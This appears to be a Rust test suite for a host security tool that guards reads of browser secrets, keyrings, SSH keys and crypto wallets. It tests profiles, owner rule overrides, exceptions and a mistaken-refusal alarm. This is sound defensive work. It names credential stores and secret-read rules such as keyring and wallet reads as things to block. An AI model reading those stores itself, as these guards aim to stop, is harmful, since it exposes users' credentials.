fn guarded(e: &Engine) -> Vec<String> {
    let mut v: Vec<String> = e.guards().into_iter().map(|g| g.class).collect();
    v.sort();
    v
}

#[test]
fn secrets_are_refused_only_when_vigil_may_act() {
    let env = Env::new("guards", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    assert_eq!(guarded(&e), ["browser_secrets", "keyrings", "ssh_keys", "wallets"]);
    // People look at their own keys on desktops.
    e.set_profile("desktop", 0).unwrap();
    assert_eq!(guarded(&e), ["browser_secrets", "keyrings", "wallets"]);
    e.set_ceiling("notify", 0).unwrap();
    assert!(guarded(&e).is_empty());
    e.set_ceiling("contain", 0).unwrap();
    assert_eq!(guarded(&e).len(), 3);
    e.panic_off(0).unwrap();
    assert!(guarded(&e).is_empty(), "shadow mode refuses nothing");
}

#[test]
fn a_rule_the_owner_softened_refuses_nothing() {
    let env = Env::new("guards-soft", "mode = \"enforce\"\n", "");
    std::fs::create_dir_all(env.etc().join("rules.d")).unwrap();
    std::fs::write(env.etc().join("rules.d/a.toml"), "notify_only = [\"browser_secrets_read\"]\ndisable = [\"wallet_read\"]\n[lists]\nkeyring_tools = [\"/usr/bin/mine\"]\n").unwrap();
    let e = env.engine();
    assert_eq!(guarded(&e), ["keyrings", "ssh_keys"]);
    let g = e.guards().into_iter().find(|g| g.class == "keyrings").unwrap();
    assert!(g.readers.iter().any(|r| r == "/usr/bin/mine") && g.above.iter().any(|r| r == "/usr/bin/pass"), "{g:?}");
}

#[test]
fn the_owners_exceptions_may_open_the_file_too() {
    let env = Env::new("guards-exc", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let out = e.handle_api(ToCore::AddException { case: None, rule: "keyring_read".into(), exe: Some("/usr/bin/true".into()), note: String::new() }, 0);
    assert!(!matches!(out.replies[0], FromCore::Error { .. }), "{:?}", out.replies);
    let of = |e: &Engine, c: &str| e.guards().into_iter().find(|g| g.class == c).unwrap();
    assert!(of(&e, "keyrings").readers.iter().any(|r| r == "/usr/bin/true"));
    assert!(!of(&e, "wallets").readers.iter().any(|r| r == "/usr/bin/true"));
    assert!(!of(&e, "keyrings").above.iter().any(|r| r == "/usr/bin/true"), "for the program itself, not for what it starts");
}

#[test]
fn a_refusal_the_rules_do_not_want_is_told() {
    let env = Env::new("mistake", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let open = |pid| ev(k(pid), 1, EventKind::FileAccess(FileAccessEvent { file: image("k").file, path: "/home/u/.local/share/keyrings/login.keyring".into(), class: "keyrings".into(), write: false, op: Default::default(), denied: true }));
    let snap = |pid, path: &str| ev(k(pid), 1, EventKind::Snapshot(SnapshotEvent { parent: k(1), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    let alarms = |e: &mut Engine| decisions(e).iter().filter(|r| r["alarm"] == "refused_by_mistake").count();
    e.on_event(snap(10, "/usr/bin/python3"), 1);
    e.on_event(open(10), 2);
    assert_eq!(alarms(&mut e), 0, "a thief");
    e.on_event(snap(11, "/usr/bin/gpg-agent"), 3);
    e.on_event(open(11), 4);
    assert_eq!(alarms(&mut e), 1);
}
